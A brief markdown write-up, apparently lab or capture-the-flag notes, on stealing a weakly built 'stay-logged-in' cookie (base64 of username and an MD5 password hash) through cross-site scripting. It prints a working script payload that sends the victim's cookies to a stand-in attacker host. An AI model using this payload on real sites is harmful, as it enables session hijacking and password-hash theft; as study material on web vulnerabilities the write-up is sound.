## Authentication Vulnerabilities - Cookie Stealing

The website authentication is vulnerable to **XSS**

Victim is able to stayed logged-in. It's username and password are stored as:
- `Set-Cookie: stay-logged-in=BASE_64_ENCODED_COOKIE`
- It's a `Base64` encoded `Cookie` containing username and password hash `base64(username:md5(password))`

### Attack
1. Create a payload to deliver to the victim
```html
<script>document.location='https://hacker-url-exploit.com/exploit/'+document.cookie</script>
```

2. Once victim visits the URL, it will send his or her `cookie`.
